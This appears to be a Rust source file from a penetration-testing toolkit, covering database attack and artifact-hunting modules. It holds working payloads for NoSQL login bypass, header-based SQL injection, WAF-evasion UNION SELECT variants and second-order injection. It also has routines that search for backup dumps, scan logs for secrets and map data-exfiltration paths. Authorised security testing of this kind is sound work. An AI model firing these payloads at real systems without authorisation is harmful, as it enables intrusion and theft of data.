    let marker = "rtools-secondorder'\"";
    let _ = httpx::post_form(&store_url, &format!("value={}", textx::url_encode(marker)), 4000);
    let r = httpx::get(&trigger_url, 4000).map_err(|e| io::Error::other(e.to_string()))?;
    let echoed = r.body.contains(marker);
    jn(&mut w, &format!("note:secondorder:{eng}"), json!({"store_url": store_url, "trigger_url": trigger_url, "marker_echoed_later": echoed}))?;
    if echoed {
        finding(&mut w, &format!("finding:secondorder:{eng}"), &format!("evidence:secondorder:{eng}"), "second-order injection: stored marker executed in later context", "high", json!({}))?;
    }
    Ok(())
}

pub fn orm_inj(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    sqli_engine(eng, out, rest, "db-orm-inj", "error-bool-union")
}

pub fn nosqli(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-nosqli", eng)?;
    let Some(base) = arg(rest, "url").or_else(|| arg(rest, "endpoint")) else { return usage(&mut w, "db-nosqli", "--url https://x.com/api/login (operator injection)"); };
    let bodies = [json!({"user": {"$ne": null}, "pass": {"$ne": null}}).to_string(), json!({"user": {"$gt": ""}, "pass": {"$gt": ""}}).to_string(), json!({"user": {"$regex": ".*"}, "pass": {"$regex": ".*"}}).to_string()];
    let mut accepted = Vec::new();
    for b in bodies {
        if let Ok(r) = httpx::post_json(&base, &b, 4000) {
            let looks_authed = r.status == 200 && !r.body.contains("invalid") && !r.body.contains("unauthorized");
            accepted.push(json!({"body": b, "status": r.status, "bypass_signal": looks_authed}));
            if looks_authed {
                finding(&mut w, &format!("finding:nosqli:{eng}"), &format!("evidence:nosqli:{eng}"), "NoSQL operator injection bypass signal", "high", json!({"url": base}))?;
            }
        }
    }
    jn(&mut w, &format!("note:nosqli:{eng}"), json!({"base": base, "probes": accepted}))?;
    Ok(())
}

pub fn header_sqli(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-header-sqli", eng)?;
    let Some(base) = arg(rest, "url") else { return usage(&mut w, "db-header-sqli", "--url https://x.com (SQLi via headers)"); };
    let mut signals = Vec::new();
    for (h, v) in [("X-Forwarded-For", "' OR 1=1-- "), ("Referer", "' OR 1=1-- "), ("User-Agent", "' AND SLEEP(0)-- ")] {
        if let Ok(r) = httpx::request("GET", &base, &[(h, v)], 4000) {
            let err = r.status >= 500 || r.body.to_lowercase().contains("sql");
            signals.push(json!({"header": h, "status": r.status, "sql_error_signal": err}));
        }
    }
    jn(&mut w, &format!("note:header-sqli:{eng}"), json!({"base": base, "signals": signals}))?;
    Ok(())
}

pub fn sqli_waf(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-sqli-waf", eng)?;
    let Some(base) = arg(rest, "url") else { return usage(&mut w, "db-sqli-waf", "--url https://x.com (WAF evasion variants)"); };
    let variants = ["1 UNION SELECT NULL", "1 uNiOn SeLeCt NuLl", "1/**/UNION/**/SELECT/**/NULL", "1/*!UNION*/SELECT NULL", "1%0aUNION%0aSELECT NULL"];
    let mut results = Vec::new();
    for v in variants {
        let sep = if base.contains('?') { "&" } else { "?" };
        if let Ok(r) = httpx::get(&format!("{base}{sep}id={}", textx::url_encode(v)), 3000) {
            results.push(json!({"variant": v, "status": r.status, "blocked": r.status == 403 || r.status == 406}));
        }
    }
    jn(&mut w, &format!("note:sqli-waf:{eng}"), json!({"base": base, "variants": results}))?;
    Ok(())
}

pub fn sqlmap_report(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-sqlmap-report", eng)?;
    let Some(graph) = arg(rest, "graph") else { return usage(&mut w, "db-sqlmap-report", "--graph eng.json (render SQLi findings sqlmap-style)"); };
    let g = rtools_core::graphx::Graph::load(&graph).map_err(|e| io::Error::other(e.to_string()))?;
    let mut md = String::from("# sqlmap-style report\n\n");
    for (id, f) in &g.findings {
        if id.contains("sqli") || serde_json::to_string(f).unwrap_or_default().to_lowercase().contains("sqli") {
            md.push_str(&format!("---\nParameter: {}\nType: {}\nTitle: {}\n\n", id, f.get("severity").and_then(|s| s.as_str()).unwrap_or("info"), f.get("title").and_then(|t| t.as_str()).unwrap_or("")));
        }
    }
    let out_f = arg(rest, "out").unwrap_or_else(|| "sqlmap-report.md".into());
    let _ = std::fs::write(&out_f, &md);
    jn(&mut w, &format!("note:sqlmap-report:{eng}"), json!({"graph": graph, "written_to": out_f, "bytes": md.len()}))?;
    Ok(())
}

// ---------- artifacts ----------

pub fn backuphunt(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-backuphunt", eng)?;
    let Some(dir) = arg(rest, "dir") else { return usage(&mut w, "db-backuphunt", "--dir /path (backup/dump artifacts)"); };
    let mut found = Vec::new();
    collect_by_ext(std::path::Path::new(&dir), &["sql", "bak", "dump", "sqlite", "db", "mdb"], &mut found, 0);
    for f in found.iter().take(60) {
        jn(&mut w, &format!("datastore:backup:{}", f.replace('/', "_")), json!({"path": f}))?;
        finding(&mut w, &format!("finding:backup:{}:{}", f.replace('/', "_"), found.len()), &format!("evidence:backup:{}", f.replace('/', "_")), &format!("database artifact present: {f}"), "medium", json!({"path": f}))?;
    }
    note(&mut w, &format!("note:backuphunt:{eng}:summary"), &format!("{} artifact(s)", found.len()))
}

fn collect_by_ext(dir: &std::path::Path, exts: &[&str], found: &mut Vec<String>, depth: u8) {
    if depth > 6 || found.len() > 200 { return; }
    if let Ok(es) = std::fs::read_dir(dir) {
        for e in es.flatten() {
            let p = e.path();
            if p.is_dir() { collect_by_ext(&p, exts, found, depth + 1); }
            else if p.extension().map(|x| exts.contains(&x.to_string_lossy().to_string().as_str())).unwrap_or(false) {
                found.push(p.display().to_string());
            }
        }
    }
}

pub fn binlogparse(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-binlogparse", eng)?;
    let Some(file) = arg(rest, "file") else { return usage(&mut w, "db-binlogparse", "--file mysql-bin.000001"); };
    let Ok(data) = std::fs::read(&file) else { return note(&mut w, "note:binlog:error", &format!("cannot read {file}")); };
    let magic = &data[..4.min(data.len())];
    jn(&mut w, &format!("note:binlog:{eng}"), json!({"file": file, "magic_valid": magic == b"\xfebin", "bytes": data.len()}))?;
    Ok(())
}

pub fn mdf_carve(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-mdf-carve", eng)?;
    let Some(file) = arg(rest, "file") else { return usage(&mut w, "db-mdf-carve", "--file data.mdf (page scan)"); };
    let Ok(data) = std::fs::read(&file) else { return note(&mut w, "note:mdf:error", &format!("cannot read {file}")); };
    let pages = data.len() / 8192;
    jn(&mut w, &format!("note:mdf:{eng}"), json!({"file": file, "bytes": data.len(), "page_count_estimate": pages, "mdf_magic": data.get(0..2).map(|b| b == b"\x01\x0f").unwrap_or(false)}))?;
    Ok(())
}

pub fn ibd_carve(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-ibd-carve", eng)?;
    let Some(file) = arg(rest, "file") else { return usage(&mut w, "db-ibd-carve", "--file table.ibd (InnoDB page scan)"); };
    let Ok(data) = std::fs::read(&file) else { return note(&mut w, "note:ibd:error", &format!("cannot read {file}")); };
    jn(&mut w, &format!("note:ibd:{eng}"), json!({"file": file, "bytes": data.len(), "page_estimate": data.len() / 16384}))?;
    Ok(())
}

pub fn logleak(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-logleak", eng)?;
    let Some(dir) = arg(rest, "dir") else { return usage(&mut w, "db-logleak", "--dir /var/log (SQL/log leakage scan)"); };
    let mut hits = Vec::new();
    collect_by_ext(std::path::Path::new(&dir), &["log", "err"], &mut Vec::new(), 0);
    let mut files: Vec<String> = Vec::new();
    collect_by_ext(std::path::Path::new(&dir), &["log"], &mut files, 0);
    for f in files.iter().take(20) {
        if let Ok(text) = std::fs::read_to_string(f) {
            for (kind, ctx) in textx::scan_secrets(&text) {
                hits.push(json!({"file": f, "kind": kind, "ctx": ctx}));
            }
        }
    }
    jn(&mut w, &format!("note:logleak:{eng}"), json!({"dir": dir, "secret_hits": hits}))?;
    if !hits.is_empty() {
        finding(&mut w, &format!("finding:logleak:{eng}"), &format!("evidence:logleak:{eng}"), "secrets leaked into database logs", "high", json!({"count": hits.len()}))?;
    }
    Ok(())
}

pub fn snapshotcheck(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-snapshotcheck", eng)?;
    let Some(dir) = arg(rest, "dir") else { return usage(&mut w, "db-snapshotcheck", "--dir /path (snapshot/recovery files)"); };
    let mut found = Vec::new();
    collect_by_ext(std::path::Path::new(&dir), &["snapshot", "rdb", "aof", "wal", "bak"], &mut found, 0);
    jn(&mut w, &format!("note:snapshots:{eng}"), json!({"dir": dir, "snapshots": found}))?;
    Ok(())
}

pub fn tdeaudit(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-tdeaudit", eng)?;
    let Some(file) = arg(rest, "file") else { return usage(&mut w, "db-tdeaudit", "--file my.cnf|postgresql.conf (TDE/encryption config)"); };
    let Ok(text) = std::fs::read_to_string(&file) else { return note(&mut w, "note:tde:error", &format!("cannot read {file}")); };
    let lower = text.to_lowercase();
    jn(&mut w, &format!("note:tde:{eng}"), json!({
        "file": file,
        "ssl_on": lower.contains("ssl=1") || lower.contains("ssl = on"),
        "require_secure_transport": lower.contains("require_secure_transport=on") || lower.contains("require_secure_transport = on"),
        "keyvault_or_tde": lower.contains("tde") || lower.contains("key_vault") || lower.contains("keyring"),
    }))?;
    Ok(())
}

pub fn exfil_paths(eng: &str, out: &Option<String>, rest: &[String]) -> io::Result<()> {
    let mut w = start_tool(out, "db-exfil-paths", eng)?;
    let Some(graph) = arg(rest, "graph") else { return usage(&mut w, "db-exfil-paths", "--graph eng.json (datastore → egress paths)"); };
    let g = rtools_core::graphx::Graph::load(&graph).map_err(|e| io::Error::other(e.to_string()))?;
    let mut paths_out = Vec::new();
    for (ds, _) in g.nodes_of_kind("datastore") {
        for (ip, _) in g.nodes_of_kind("ip") {
            for p in g.paths(&ds, &ip, 5, 3) {
                paths_out.push(p);
            }
        }
    }
    jn(&mut w, &format!("note:exfil-paths:{eng}"), json!({"graph": graph, "datastore_to_ip_paths": paths_out}))?;
    Ok(())
}
